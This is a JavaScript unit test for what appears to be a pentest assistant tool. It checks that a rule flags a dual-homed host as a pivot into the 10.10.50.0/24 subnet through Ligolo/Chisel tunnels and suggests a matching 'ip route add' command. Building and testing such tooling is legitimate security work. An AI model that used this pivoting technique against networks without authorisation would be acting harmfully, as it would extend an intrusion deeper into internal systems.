test('pivot-subnet-reachable: a dual-homed box (nxcplus-loot fixture) gives a HIGH route line for Ligolo', () => {
  const s = S.build({boxes: boxesFromPaste(), creds: []});
  const out = R.evaluate(rule('pivot-subnet-reachable'), s);
  assert.equal(out.length, 1);
  assert.equal(out[0].text, 'Pivot available via IP 2 - MS01: subnet 10.10.50.0/24 is reachable via Ligolo/Chisel through this host.');
  assert.equal(out[0].short, 'Pivot via IP 2 - MS01 → 10.10.50.0/24');
  assert.equal(out[0].command, 'sudo ip route add 10.10.50.0/24 dev ligolo');
  assert.equal(out[0].confidence, 'high');
});
